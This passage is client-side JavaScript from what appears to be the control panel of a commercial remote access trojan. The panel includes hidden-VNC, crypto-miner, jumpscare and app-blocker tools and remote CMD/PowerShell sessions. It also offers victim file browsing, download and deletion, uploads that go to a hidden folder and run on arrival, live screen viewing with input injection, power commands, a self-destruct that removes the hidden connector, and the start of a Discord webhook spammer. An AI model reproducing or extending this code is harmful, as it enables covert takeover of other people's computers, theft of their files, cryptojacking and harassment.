      if (name === 'hvnc') hvncResetUI();
      if (name === 'miner') openDvMinerTool();
      // Auto-sync blocker state from target
      if (name === 'blocker' && activeDeviceId) {
        send({ type: 'get_blocked_apps', deviceId: activeDeviceId });
      }
      if (name === 'jumpscare') {
        jumpscareDurationChange(document.getElementById('js-duration')?.value || 4);
        resetJumpscarePreview();
        setJumpscareStatus('Ready - the device will show the alert fullscreen until the timer ends.', '');
      }
    }
  }

  function closeToolView() {
    // Stop RDP/HVNC streams when navigating away
    if (rdpActive) stopRdp();
    if (hvncActive) stopHvnc();
    resetJumpscarePreview();
    const views = document.querySelectorAll('.tool-view');
    views.forEach(v => v.style.display = 'none');
    document.getElementById('tools-menu').style.display = 'flex';
  }

  // ══════════════════════════════════════════════════════════════════════════════
  // ── TERMINAL ─────────────────────────────────────────────────────────────────
  // ══════════════════════════════════════════════════════════════════════════════
  function handleTerminalOutput(msg) {
    const sid = msg.sessionId;
    if (!sid || !sessions[sid]) return;
    const sess = sessions[sid];
    // If we only had the placeholder initialization line, clear it
    if (sess.lines.length === 1 && sess.lines[0].text.startsWith('[Initializing')) {
      sess.lines = [];
      if (sid === activeSessionId && $termOutput) $termOutput.innerHTML = '';
    }
    sess.lines.push({ cls: 'terminal-line', text: msg.data });
    if (sid === activeSessionId) appendTerminalLine('terminal-line', msg.data);
  }

  function appendTerminalLine(cls, text) {
    if (!$termOutput) return;
    const div = document.createElement('div');
    div.className = cls;
    div.textContent = text;
    $termOutput.appendChild(div);
    $termOutput.scrollTop = $termOutput.scrollHeight;
  }

  function newSession(shell) {
    closeNewSessionMenu();

    if (shell === 'powershell') {
      const isPro = _ccUser && _ccUser.plan === 'pro' && (!_ccUser.plan_expires_at || _ccUser.plan_expires_at > Date.now());
      if (!isPro) {
        showProRequired('powershell');
        return;
      }
    }

    if (!activeDeviceId) {
      const devIds = Object.keys(devices);
      if (devIds.length > 0) {
        activeDeviceId = devIds[0];
      } else {
        alert('Please connect or select an active device first.');
        return;
      }
    }
    const id    = genUUID();
    const num   = Object.values(sessions).filter(s => s.shell === shell).length + 1;
    const label = `${shell === 'powershell' ? 'PS' : 'CMD'} ${num}`;
    const placeholder = `[Initializing ${shell === 'powershell' ? 'Windows PowerShell' : 'Command Prompt'} session...]`;
    sessions[id] = { id, shell, label, lines: [{ cls: 'terminal-line', text: placeholder }], history: [], histIdx: -1 };
    send({ type: 'terminal_open', deviceId: activeDeviceId, sessionId: id, shell });

    // Open terminal tool view and switch to the new session
    openToolView('terminal');
    switchSession(id);
    renderSessionTabs();
  }

  function switchSession(id) {
    if (!sessions[id]) return;
    activeSessionId = id;
    renderSessionTabs();
    if ($termOutput) {
      $termOutput.innerHTML = '';
      sessions[id].lines.forEach(l => appendTerminalLine(l.cls, l.text));
      $termOutput.scrollTop = $termOutput.scrollHeight;
      $termOutput.style.display = '';
    }

    if ($termPrompt) $termPrompt.style.color = sessions[id].shell === 'powershell' ? '#569cd6' : 'var(--green)';
    if ($termInput) {
      $termInput.placeholder  = sessions[id].shell === 'powershell' ? 'PowerShell command…' : 'CMD command…';
      $termInput.focus();
    }

    if ($termEmpty)    $termEmpty.style.display    = 'none';
    if ($termInputRow) $termInputRow.style.display = '';
  }

  function closeSession(id) {
    if (!sessions[id]) return;
    if (activeDeviceId) send({ type: 'terminal_close', deviceId: activeDeviceId, sessionId: id });
    delete sessions[id];
    const remaining = Object.keys(sessions);
    if (remaining.length > 0) {
      switchSession(remaining[remaining.length - 1]);
    } else {
      activeSessionId = null;
      if ($termOutput)   { $termOutput.innerHTML = ''; $termOutput.style.display = 'none'; }
      if ($termEmpty)    $termEmpty.style.display    = 'flex';
      if ($termInputRow) $termInputRow.style.display = 'none';
    }
    renderSessionTabs();
  }

  function renderSessionTabs() {
    if (!$termTabs) return;
    $termTabs.innerHTML = '';
    Object.values(sessions).forEach(sess => {
      const tab = document.createElement('button');
      tab.className = 'term-tab' + (sess.id === activeSessionId ? ' active' : '');
      tab.id = `term-tab-${sess.id}`;
      const isPS = sess.shell === 'powershell';
      tab.innerHTML = `
        <span class="term-tab-shell ${isPS ? 'term-tab-ps' : 'term-tab-cmd'}">${isPS ? 'PS' : 'CMD'}</span>
        <span class="term-tab-label">${escHtml(sess.label)}</span>
        <span class="term-tab-close" data-sid="${sess.id}">×</span>
      `;
      tab.addEventListener('click', e => {
        if (e.target.dataset.sid) closeSession(e.target.dataset.sid);
        else switchSession(sess.id);
      });
      $termTabs.appendChild(tab);
    });
  }

  function toggleNewSessionMenu(e) {
    if (e && e.stopPropagation) e.stopPropagation();
    termNewMenuOpen = !termNewMenuOpen;
    const menu = document.getElementById('term-new-menu');
    if (menu) menu.classList.toggle('open', termNewMenuOpen);
  }

  function closeNewSessionMenu() {
    termNewMenuOpen = false;
    const menu = document.getElementById('term-new-menu');
    if (menu) menu.classList.remove('open');
  }

  function clearTerminal() {
    if (activeSessionId && sessions[activeSessionId]) sessions[activeSessionId].lines = [];
    if ($termOutput) $termOutput.innerHTML = '';
  }

  // Terminal keyboard
  $termInput.addEventListener('keydown', e => {
    if (!activeSessionId || !sessions[activeSessionId]) return;
    const sess = sessions[activeSessionId];
    if (e.key === 'Enter') {
      e.preventDefault();
      const cmd = $termInput.value.trim();
      if (!cmd) return;
      sess.history.unshift(cmd);
      sess.histIdx = -1;
      const echo = { cls: 'terminal-line terminal-echo', text: '> ' + cmd };
      sess.lines.push(echo);
      appendTerminalLine(echo.cls, echo.text);
      send({ type: 'terminal_input', deviceId: activeDeviceId, sessionId: activeSessionId, data: cmd });
      $termInput.value = '';
    }
    if (e.key === 'ArrowUp') {
      e.preventDefault();
      if (!sess.history.length) return;
      sess.histIdx = Math.min(sess.histIdx + 1, sess.history.length - 1);
      $termInput.value = sess.history[sess.histIdx] || '';
    }
    if (e.key === 'ArrowDown') {
      e.preventDefault();
      sess.histIdx = Math.max(sess.histIdx - 1, -1);
      $termInput.value = sess.histIdx >= 0 ? (sess.history[sess.histIdx] || '') : '';
    }
  });

  // ══════════════════════════════════════════════════════════════════════════════
  // ── FILE EXPLORER ────────────────────────────────────────────────────────────
  // ══════════════════════════════════════════════════════════════════════════════
  function fsNavigateTo(path) {
    if (!activeDeviceId) return;
    $filesSpinner.style.display = 'flex';
    send({ type: 'fs_list', deviceId: activeDeviceId, path: path || 'drives' });
  }

  function navigateUp() {
    if (fsParentPath !== null) fsNavigateTo(fsParentPath);
  }

  function refreshFiles() { fsNavigateTo(fsCurrentPath); }

  function handleFsEntries(msg) {
    if (msg.deviceId !== activeDeviceId) return;
    $filesSpinner.style.display = 'none';
    if (msg.error) { renderFsError(msg.error); return; }
    fsCurrentPath = msg.path;
    fsParentPath  = msg.parent ?? null;
    $filesBreadcrumb.textContent = msg.path === 'drives' ? 'This PC' : msg.path;
    $filesBreadcrumb.title       = msg.path;
    $filesUpBtn.disabled         = fsParentPath === null;
    renderFsEntries(msg.entries || []);
  }

  function renderFsError(err) {
    $filesList.innerHTML = `<div class="files-error">⚠ ${escHtml(err)}</div>`;
  }

  function renderFsEntries(entries) {
    $filesList.innerHTML = '';
    if (!entries.length) { $filesList.innerHTML = '<div class="files-empty">Empty folder</div>'; return; }

    entries.forEach(entry => {
      const isDir  = entry.type === 'dir';
      const fullPath = fsCurrentPath === 'drives'
        ? entry.name
        : fsCurrentPath.replace(/\\$/, '') + '\\' + entry.name;
      const row = document.createElement('div');
      row.className = `file-entry${isDir ? ' file-dir' : ''}`;
      row.innerHTML = `
        <div class="file-icon">
          ${isDir
            ? `<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" width="16" height="16"><path d="M22 19a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h5l2 3h9a2 2 0 0 1 2 2z" fill="rgba(108,99,255,.15)" stroke="var(--accent)"/></svg>`
            : `<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" width="16" height="16"><path d="M13 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V9z"/><polyline points="13 2 13 9 20 9"/></svg>`
          }
        </div>
        <div class="file-name">${escHtml(entry.name)}</div>
        <div class="file-meta">
          <span class="file-size">${isDir ? '' : formatSize(entry.size)}</span>
          <span class="file-date">${entry.modified ? formatDate(entry.modified) : ''}</span>
        </div>
        <div class="file-actions" style="display:flex; gap:4px; align-items:center;">
          ${!isDir ? `<button class="file-dl-btn" data-path="${escAttr(fullPath)}" title="Download">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" width="11" height="11"><polyline points="8 17 12 21 16 17"/><line x1="12" y1="12" x2="12" y2="21"/><path d="M20.88 18.09A5 5 0 0 0 18 9h-1.26A8 8 0 1 0 3 16.29"/></svg>
          </button>` : `<button class="file-dl-btn file-folder-dl-btn" data-path="${escAttr(fullPath)}" title="Download as ZIP">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" width="11" height="11"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" y1="15" x2="12" y2="3"/></svg>
          </button>`}
          <button class="file-dl-btn file-rename-btn" data-path="${escAttr(fullPath)}" title="Rename">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" width="11" height="11"><path d="M12 20h9"/><path d="M16.5 3.5a2.121 2.121 0 0 1 3 3L7 19l-4 1 1-4L16.5 3.5z"/></svg>
          </button>
          <button class="file-dl-btn file-delete-btn" data-path="${escAttr(fullPath)}" title="Delete" style="color: #ef4444;">
            <span style="font-size: 0.75rem; font-weight: bold; letter-spacing: 0.5px;">Delete</span>
          </button>
        </div>
      `;
      if (isDir) row.addEventListener('click', (e) => {
        if (e.target.closest('.file-dl-btn')) return; // don't navigate on action click
        fsNavigateTo(fullPath);
      });
      const dlBtn = row.querySelector('.file-dl-btn[title="Download"], .file-dl-btn[title="Download as ZIP"]');
      if (dlBtn) {
        dlBtn.addEventListener('click', e => {
          e.stopPropagation();
          if (isDir) downloadFolder(dlBtn.dataset.path, dlBtn);
          else downloadFile(dlBtn.dataset.path);
        });
      }
      const renBtn = row.querySelector('.file-rename-btn');
      if (renBtn) {
        renBtn.addEventListener('click', e => {
          e.stopPropagation();
          renameFile(renBtn.dataset.path);
        });
      }
      const delBtn = row.querySelector('.file-delete-btn');
      if (delBtn) {
        delBtn.addEventListener('click', e => {
          e.stopPropagation();
          deleteFile(delBtn.dataset.path);
        });
      }
      $filesList.appendChild(row);
    });
  }

  function downloadFile(path) {
    if (!activeDeviceId || !path) return;
    send({ type: 'fs_download', deviceId: activeDeviceId, path });
  }

  function downloadFolder(path, btnEl) {
    if (!activeDeviceId || !path) return;
    // Show loading spinner on button while zip is being built
    if (btnEl) {
      btnEl.innerHTML = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" width="11" height="11"><circle cx="12" cy="12" r="9" stroke-dasharray="28" stroke-dashoffset="14"><animateTransform attributeName="transform" type="rotate" from="0 12 12" to="360 12 12" dur="0.8s" repeatCount="indefinite"/></circle></svg>';
      btnEl.disabled = true;
    }
    send({ type: 'fs_download_folder', deviceId: activeDeviceId, path });
  }

  function handleFsFileData(msg) {
    if (msg.error) { alert('Download failed: ' + msg.error); return; }
    const bytes = atob(msg.data);
    const arr   = new Uint8Array(bytes.length);
    for (let i = 0; i < bytes.length; i++) arr[i] = bytes.charCodeAt(i);
    const blob = new Blob([arr]);
    const url  = URL.createObjectURL(blob);
    const a    = document.createElement('a');
    a.href = url; a.download = msg.name || 'download'; a.click();
    URL.revokeObjectURL(url);
  }

  function deleteFile(path) {
    if (!activeDeviceId) return;
    showConfirm(
      'Delete File/Folder', 
      `Are you sure you want to delete:\n${path}`, 
      'Delete', 
      'btn-confirm-danger', 
      () => {
        send({ type: 'fs_delete', deviceId: activeDeviceId, path });
      }
    );
  }

  function renameFile(path) {
    if (!activeDeviceId) return;
    const newName = prompt('Enter new name or path:', path);
    if (newName && newName !== path) {
      send({ type: 'fs_rename', deviceId: activeDeviceId, old_path: path, new_path: newName });
    }
  }

  function handleFsDeleteOk(msg) {
    if (msg.error) { alert('Delete failed: ' + msg.error); return; }
    refreshFiles();
  }

  function handleFsRenameOk(msg) {
    if (msg.error) { alert('Rename failed: ' + msg.error); return; }
    refreshFiles();
  }

  // ── File Upload with Options & 100 MB Chunked Transfer ─────────────────────────
  const MAX_UPLOAD_BYTES = 100 * 1024 * 1024; // 100 MB Maximum Limit
  const CHUNK_SIZE = 256 * 1024; // 256 KB chunks (safe behind Cloudflare WebSocket frame limits)
  let pendingUploadFiles = [];

  function handleUploadSelection(e) {
    const input = (e && e.target) || document.getElementById('upload-input');
    if (!input) return;
    if (_ccUser && _ccUser.plan !== 'pro') {
      input.value = '';
      showProRequired('fs_upload');
      return;
    }
    pendingUploadFiles = Array.from(input.files || []);
    if (!pendingUploadFiles.length || !activeDeviceId) return;

    // Check 100 MB file limit immediately
    for (const f of pendingUploadFiles) {
      if (f.size > MAX_UPLOAD_BYTES) {
        alert(`❌ File "${f.name}" is too large (${(f.size / 1024 / 1024).toFixed(1)} MB).\nMaximum file upload limit is 100 MB.`);
        cancelUpload();
        return;
      }
    }
    
    // Show modal
    const $list = document.getElementById('upload-file-list');
    if ($list) {
      $list.innerHTML = pendingUploadFiles.map(f => `<div>• ${escHtml(f.name)} (${formatSize(f.size)})</div>`).join('');
    }
    
    const optHidden = document.getElementById('upload-opt-hidden');
    const optRun    = document.getElementById('upload-opt-run');
    if (optHidden) optHidden.checked = false;
    if (optRun)    optRun.checked = false;
    const overlay   = document.getElementById('upload-overlay');
    if (overlay)   overlay.classList.add('active');
  }

  function cancelUpload() {
    pendingUploadFiles = [];
    const input = document.getElementById('upload-input');
    if (input) input.value = '';
    const overlay = document.getElementById('upload-overlay');
    if (overlay) overlay.classList.remove('active');
  }

  // Pending agent acknowledgements for dashboard uploads (wait for real agent responses)
  const _fsUploadWaiters = {};
  function waitFsUpload(type, timeoutMs) {
    return new Promise((resolve, reject) => {
      const timer = setTimeout(() => {
        if (_fsUploadWaiters[type] === handler) delete _fsUploadWaiters[type];
        reject(new Error('Timed out waiting for the device to respond (' + type + ')'));
      }, timeoutMs || 30000);
      const handler = (msg) => { clearTimeout(timer); delete _fsUploadWaiters[type]; resolve(msg); };
      _fsUploadWaiters[type] = handler;
    });
  }
  function handleFsUploadStartAck(msg) {
    if (_fsUploadWaiters.fs_upload_start_ack) { _fsUploadWaiters.fs_upload_start_ack(msg); return; }
  }

  async function uploadFileChunked(file, targetPath, runAfter, targetDevId) {
    if (!ws || ws.readyState !== WebSocket.OPEN) throw new Error('Not connected to the server');
    const totalSize = file.size;
    const totalChunks = Math.max(1, Math.ceil(totalSize / CHUNK_SIZE));
    const uploadId = 'up_' + Date.now() + '_' + Math.random().toString(36).substring(2, 8);

    const ackPromise = waitFsUpload('fs_upload_start_ack', 15000);
    send({
      type: 'fs_upload_start',
      deviceId: targetDevId,
      uploadId: uploadId,
      path: targetPath,
      name: file.name,
      total_size: totalSize,
      total_chunks: totalChunks,
      run_after: runAfter
    });
    const ack = await ackPromise;
    if (ack && ack.error) throw new Error(ack.error);
    const finalName = (ack && ack.name) || file.name;

    let offset = 0;
    let chunkIndex = 0;
    while (offset < totalSize) {
      if (activeDeviceId !== targetDevId) throw new Error('Active device switched during upload');
      const slice = file.slice(offset, offset + CHUNK_SIZE);
      const b64Chunk = await new Promise((resolve, reject) => {
        const reader = new FileReader();
        reader.onload = () => {
          const res = reader.result || '';
          const commaIdx = res.indexOf(',');
          resolve(commaIdx >= 0 ? res.substring(commaIdx + 1) : res);
        };
        reader.onerror = () => reject(new Error('Could not read the local file'));
        reader.readAsDataURL(slice);
      });

      // Back-pressure so large uploads don't overflow the WebSocket buffer
      let guard = 0;
      while (ws && ws.bufferedAmount > 2 * 1024 * 1024 && guard++ < 800) {
        await new Promise(r => setTimeout(r, 25));
      }
      if (!ws || ws.readyState !== WebSocket.OPEN) throw new Error('Connection to server lost during upload');
      send({
        type: 'fs_upload_chunk',
        deviceId: targetDevId,
        uploadId: uploadId,
        chunk_index: chunkIndex,
        total_chunks: totalChunks,
        data: b64Chunk
      });

      offset += CHUNK_SIZE;
      chunkIndex++;
      await new Promise(r => setTimeout(r, 8));
    }

    const donePromise = waitFsUpload('fs_upload_ok', 120000);
    send({
      type: 'fs_upload_finish',
      deviceId: targetDevId,
      uploadId: uploadId
    });
    const res = await donePromise;
    if (res && (res.error || res.success === false)) throw new Error(res.error || 'Upload failed');
    return Object.assign({ name: finalName }, res || {});
  }

  function confirmUpload() {
    if (_ccUser && _ccUser.plan !== 'pro') {
      cancelUpload();
      showProRequired('fs_upload');
      return;
    }
    if (!pendingUploadFiles.length || !activeDeviceId) return;
    
    for (const f of pendingUploadFiles) {
      if (f.size > MAX_UPLOAD_BYTES) {
        alert(`❌ File "${f.name}" exceeds the 100 MB limit (${(f.size / 1024 / 1024).toFixed(1)} MB).\nPlease select a file under 100 MB.`);
        cancelUpload();
        return;
      }
    }

    const useHidden = document.getElementById('upload-opt-hidden').checked;
    const runAfter  = document.getElementById('upload-opt-run').checked;
    
    // Determine target path
    let targetPath = fsCurrentPath === 'drives' ? 'C:\\' : fsCurrentPath;
    if (useHidden) {
      targetPath = '<HIDDEN>';
    }

    const filesToUpload = [...pendingUploadFiles];
    const devId = activeDeviceId;
    cancelUpload(); // Hide modal and clear input

    (async () => {
      for (const file of filesToUpload) {
        try {
          const res = await uploadFileChunked(file, targetPath, runAfter, devId);
          const savedPath = (res && res.path) || '';
          if (res && res.fallback) {
            alert(`Uploaded "${file.name}" to:\n${savedPath}\n\nThe selected folder was not writable, so it was saved to your Downloads folder instead.`);
          }
          refreshFiles();
        } catch (err) {
          alert(`Upload failed for "${file.name}": ${err.message}`);
          refreshFiles();
        }
      }
    })();
  }

  function handleFsUploadOk(msg) {
    if (_fsUploadWaiters.fs_upload_ok) { _fsUploadWaiters.fs_upload_ok(msg); return; }
    if (msg && msg.error) {
      alert('Upload failed: ' + msg.error);
    }
    refreshFiles();
  }

  // ══════════════════════════════════════════════════════════════════════════════
  // ── VIEWER & MULTI-MONITOR ───────────────────────────────────────────────────
  // ══════════════════════════════════════════════════════════════════════════════
  let activeMonitorIdx = 1;
  let deviceMonitors = [];

  function toggleMonitorMenu() {
    const menu = document.getElementById('monitor-select-menu');
    if (!menu) return;
    const isOpen = menu.style.display === 'flex';
    menu.style.display = isOpen ? 'none' : 'flex';
  }

  function selectMonitor(idx) {
    if (!activeDeviceId) return;
    activeMonitorIdx = idx;
    send({ type: 'switch_monitor', deviceId: activeDeviceId, index: idx });
    const lbl = document.getElementById('btn-monitor-label');
    if (lbl) lbl.textContent = `Screen ${idx}`;
    const menu = document.getElementById('monitor-select-menu');
    if (menu) menu.style.display = 'none';
    updateMonitorMenuUI();
  }

  function updateMonitorMenuUI() {
    const menu = document.getElementById('monitor-select-menu');
    if (!menu) return;
    const list = deviceMonitors.length > 0 ? deviceMonitors : (function(){
      const dev = devices[activeDeviceId];
      const cnt = (dev && dev.monitor_count) || 1;
      const arr = [];
      for (let i = 1; i <= cnt; i++) arr.push({ index: i, w: 0, h: 0 });
      return arr;
    })();
    menu.innerHTML = list.map(m => {
      const isSel = m.index === activeMonitorIdx;
      return `<button onclick="App.selectMonitor(${m.index})" style="display:flex;align-items:center;justify-content:space-between;gap:8px;padding:7px 10px;border-radius:6px;border:none;background:${isSel ? 'rgba(99,102,241,0.2)' : 'transparent'};color:${isSel ? '#818cf8' : 'var(--text-1)'};font-size:11.5px;font-weight:${isSel ? '600' : '400'};cursor:pointer;text-align:left;transition:background .15s;width:100%;" onmouseover="if(!${isSel})this.style.background='var(--bg-3)'" onmouseout="if(!${isSel})this.style.background='transparent'">
        <span style="display:flex;align-items:center;gap:6px;"><svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="2" y="3" width="20" height="14" rx="2"/><line x1="8" y1="21" x2="16" y2="21"/><line x1="12" y1="17" x2="12" y2="21"/></svg> Screen ${m.index}</span>
        <span style="font-size:10px;color:var(--text-3);font-family:var(--mono);">${(m.w && m.h) ? m.w + '×' + m.h : ''}</span>
        ${isSel ? '<span style="color:#818cf8;font-size:12px;">✓</span>' : ''}
      </button>`;
    }).join('');
  }

  function handleMonitorSwitched(msg) {
    activeMonitorIdx = msg.index || 1;
    const lbl = document.getElementById('btn-monitor-label');
    if (lbl) lbl.textContent = `Screen ${activeMonitorIdx}`;
    updateMonitorMenuUI();
  }

  function handleMonitorsInfo(msg) {
    deviceMonitors = msg.monitors || [];
    const wrap = document.getElementById('monitor-switcher-wrap');
    if (wrap) {
      wrap.style.display = 'block';
    }
    if (msg.active) activeMonitorIdx = msg.active;
    const lbl = document.getElementById('btn-monitor-label');
    if (lbl) lbl.textContent = `Screen ${activeMonitorIdx}`;
    updateMonitorMenuUI();
  }

  // Close monitor dropdown on outside click
  document.addEventListener('click', (e) => {
    const wrap = document.getElementById('monitor-switcher-wrap');
    const menu = document.getElementById('monitor-select-menu');
    if (wrap && menu && !wrap.contains(e.target)) {
      menu.style.display = 'none';
    }
  });

  function openViewer(deviceId) {
    const device = devices[deviceId];
    if (!device) return;
    if (device.locked) {
      showProRequired('device_limit');
      return;
    }
    if (sysAudioActive && activeDeviceId && activeDeviceId !== deviceId) stopAudioListen();
    const _prevActive = activeDeviceId;
    activeDeviceId = deviceId;
    if (_prevActive && _prevActive !== deviceId && devices[_prevActive]) {
      send({ type: 'subscribe', deviceId: _prevActive, background: true });
    }

    $viewerHostname.textContent = device.hostname;
    $viewerRes.textContent      = `${device.resolution.w}×${device.resolution.h}`;
    $viewerFps.textContent      = '-- fps';
    updateStartupToggle(device.startup || false);

    // Multi-monitor reset
    activeMonitorIdx = 1;
    deviceMonitors = device.monitors || [];
    const monWrap = document.getElementById('monitor-switcher-wrap');
    const monLbl  = document.getElementById('btn-monitor-label');
    if (monLbl) monLbl.textContent = 'Screen 1';
    if (monWrap) {
      monWrap.style.display = 'block';
    }
    updateMonitorMenuUI();
    send({ type: 'get_monitors', deviceId: activeDeviceId });

    // Subscribe for live full-FPS frames
    send({ type: 'subscribe', deviceId, background: false });

    // Reset state
    isFullscreen = false;
    $viewerOverlay.classList.remove('fullscreen');
    syncFullscreenButtons();

    inputEnabled = false;
    updateInputBtn();

    // Reset file explorer
    fsCurrentPath = 'drives';
    fsParentPath  = null;

    // Reset terminal display (sessions are still running if reconnecting)
    if (activeSessionId && sessions[activeSessionId]) {
      // Re-render current session output
    }

    $viewerOverlay.classList.add('active');
    document.body.style.overflow = 'hidden';

    // Auto-load system info and show it as the default view
    openToolView('sysinfo');
    document.getElementById('sysinfo-content').innerHTML = '<div style="text-align:center;color:var(--text-3);padding:20px 0">Loading…</div>';
    send({ type: 'sys_info', deviceId: activeDeviceId });

    // Refresh startup toggle state from the agent to ensure it's always accurate
    send({ type: 'get_startup_status', deviceId: activeDeviceId });

    // Show miner button if this device has a miner connected
    refreshDeviceMinerButton();
  }

  function closeViewer() {
    // Close all terminal sessions
    Object.keys(sessions).forEach(sid => {
      send({ type: 'terminal_close', deviceId: activeDeviceId, sessionId: sid });
      delete sessions[sid];
    });
    activeSessionId = null;
    $termOutput.innerHTML       = '';
    $termTabs.innerHTML         = '';
    $termEmpty.style.display    = 'flex';
    $termOutput.style.display   = 'none';
    $termInputRow.style.display = 'none';

    const monMenu = document.getElementById('monitor-select-menu');
    if (monMenu) monMenu.style.display = 'none';
    const monWrap = document.getElementById('monitor-switcher-wrap');
    if (monWrap) monWrap.style.display = 'none';

    if (sysAudioActive) stopAudioListen();
    $viewerOverlay.classList.remove('active', 'fullscreen');
    isFullscreen   = false;
    syncFullscreenButtons();
    activeDeviceId = null;
    inputEnabled   = false;
    document.body.style.overflow = '';
    
    cleanupSessionUI();
    resetJumpscarePreview();

    // Re-subscribe thumbnails in background mode (1 FPS) instead of full FPS
    Object.keys(devices).forEach(id => {
      if (!_subscribedDevices.has(id)) _subscribedDevices.add(id);
      send({ type: 'subscribe', deviceId: id, background: true });
    });
  }

  // ── Fullscreen ───────────────────────────────────────────────────────────────
  function syncFullscreenButtons() {
    if ($fsIconExpand) $fsIconExpand.style.display = isFullscreen ? 'none' : '';
    if ($fsIconShrink) $fsIconShrink.style.display = isFullscreen ? '' : 'none';
    if ($btnFullscreen) $btnFullscreen.classList.toggle('active', isFullscreen);
    if ($btnFullscreenLabel) $btnFullscreenLabel.textContent = isFullscreen ? 'Exit Fullscreen' : 'Fullscreen';
  }

  function toggleFullscreen() {
    isFullscreen = !isFullscreen;
    $viewerOverlay.classList.toggle('fullscreen', isFullscreen);
    syncFullscreenButtons();
  }

  // ── Input toggle ─────────────────────────────────────────────────────────────
  function toggleInput() {
    inputEnabled = !inputEnabled;
    updateInputBtn();
    $cursorOverlay.style.cursor = inputEnabled ? 'none' : 'default';
  }

  function updateInputBtn() {
    $btnToggleInput.classList.toggle('active', inputEnabled);
    $btnInputLabel.textContent = `Input: ${inputEnabled ? 'ON' : 'OFF'}`;
  }

  // ── Power commands ────────────────────────────────────────────────────────────
  function sendShutdown() {
    showConfirm(
      '⏻ Shutdown Device',
      `Shut down <strong>${escHtml(devices[activeDeviceId]?.hostname || 'this device')}</strong>? It will power off in 10 seconds.`,
      'Shutdown', 'btn-confirm-danger',
      () => { send({ type: 'shutdown', deviceId: activeDeviceId }); closeViewer(); }
    );
  }

  function sendRestart() {
    showConfirm(
      '🔄 Restart Device',
      `Restart <strong>${escHtml(devices[activeDeviceId]?.hostname || 'this device')}</strong>? It will reboot in 10 seconds.`,
      'Restart', 'btn-confirm-warning',
      () => { send({ type: 'restart', deviceId: activeDeviceId }); closeViewer(); }
    );
  }

  function sendSelfDestruct() {
    showConfirm(
      '⚠️ Remove Device',
      `<strong>NOTE:</strong> This will remove the connector files and hidden folder from <strong>${escHtml(devices[activeDeviceId]?.hostname || 'this device')}</strong> and end the session.<br><br>Are you absolutely sure?`,
      'Remove Device', 'btn-confirm-danger',
      () => { send({ type: 'self_destruct', deviceId: activeDeviceId }); closeViewer(); }
    );
  }

  // ── Confirm modal ─────────────────────────────────────────────────────────────
  function showConfirm(title, message, okLabel, okClass, onOk) {
    $confirmTitle.textContent = title;
    $confirmMessage.innerHTML = message;
    $confirmOk.textContent    = okLabel;
    $confirmOk.className      = `btn-confirm-ok ${okClass}`;
    confirmCallback = onOk;
    $confirmOverlay.classList.add('active');
    $confirmOk.onclick = () => {
      $confirmOverlay.classList.remove('active');
      if (confirmCallback) confirmCallback();
      confirmCallback = null;
    };
  }

  function closeConfirm() {
    $confirmOverlay.classList.remove('active');
    confirmCallback = null;
  }

  // ── Input relay ───────────────────────────────────────────────────────────────
  function canvasToRemote(cx, cy) {
    const rect   = $screenCanvas.getBoundingClientRect();
    const device = devices[activeDeviceId];
    if (!device) return null;
    return {
      x: Math.round((cx - rect.left)  * (device.resolution.w / rect.width)),
      y: Math.round((cy - rect.top)   * (device.resolution.h / rect.height)),
    };
  }

  function sendInput(event) {
    if (!inputEnabled || !activeDeviceId) return;
    send({ type: 'input', deviceId: activeDeviceId, event });
  }

  $cursorOverlay.addEventListener('mousemove',  e => {
    if (!inputEnabled) return;
    const p = canvasToRemote(e.clientX, e.clientY);
    if (p) sendInput({ type: 'mouse_move', ...p });
  });
  $cursorOverlay.addEventListener('mousedown',  e => {
    const p = canvasToRemote(e.clientX, e.clientY);
    if (p) sendInput({ type: 'mouse_down', button: e.button === 2 ? 'right' : 'left', ...p });
  });
  $cursorOverlay.addEventListener('mouseup',    e => {
    const p = canvasToRemote(e.clientX, e.clientY);
    if (p) sendInput({ type: 'mouse_up', button: e.button === 2 ? 'right' : 'left', ...p });
  });
  $cursorOverlay.addEventListener('click',      e => {
    const p = canvasToRemote(e.clientX, e.clientY);
    if (p) sendInput({ type: 'click', button: e.button === 2 ? 'right' : 'left', ...p });
  });
  $cursorOverlay.addEventListener('dblclick',   e => {
    const p = canvasToRemote(e.clientX, e.clientY);
    if (p) sendInput({ type: 'double_click', ...p });
  });
  $cursorOverlay.addEventListener('wheel',      e => {
    e.preventDefault();
    sendInput({ type: 'scroll', dx: e.deltaX, dy: e.deltaY });
  }, { passive: false });
  $cursorOverlay.addEventListener('contextmenu', e => e.preventDefault());

  document.addEventListener('keydown', e => {
    if (document.activeElement === $termInput) return;
    if (!$viewerOverlay.classList.contains('active')) return;
    if (e.key === 'Escape' && isFullscreen) { e.preventDefault(); toggleFullscreen(); return; }
    if (!inputEnabled) { if (e.key === 'Escape') closeViewer(); return; }
    e.preventDefault();
    sendInput({ type: 'key_down', key: e.key, code: e.code });
  });

  document.addEventListener('keyup', e => {
    if (document.activeElement === $termInput) return;
    if (!$viewerOverlay.classList.contains('active') || !inputEnabled) return;
    sendInput({ type: 'key_up', key: e.key, code: e.code });
  });

  document.addEventListener('click', e => {
    if (!e.target.closest('#term-new-btn') && !e.target.closest('#term-new-menu')) closeNewSessionMenu();
  });

  // ── Crow Extra: Discord Webhook Spammer ───────────────────────────────────
  const _whState = { live: [], running: false, sent: 0, failed: 0 };

  function extraWhLog(line) {
    const el = document.getElementById('wh-log');
    if (!el) return;
    const ts = new Date().toLocaleTimeString('en', { hour12: false });
    el.textContent += `\n[${ts}] ${line}`;
    const lines = el.textContent.split('\n');
    if (lines.length > 400) el.textContent = lines.slice(lines.length - 400).join('\n');
    el.scrollTop = el.scrollHeight;
  }

  function extraWhUrls() {
    const el = document.getElementById('wh-urls');
    if (!el) return [];
    const seen = new Set();
    const out = [];
    String(el.value || '').split(/\r?\n/).forEach(line => {
      const u = line.trim();
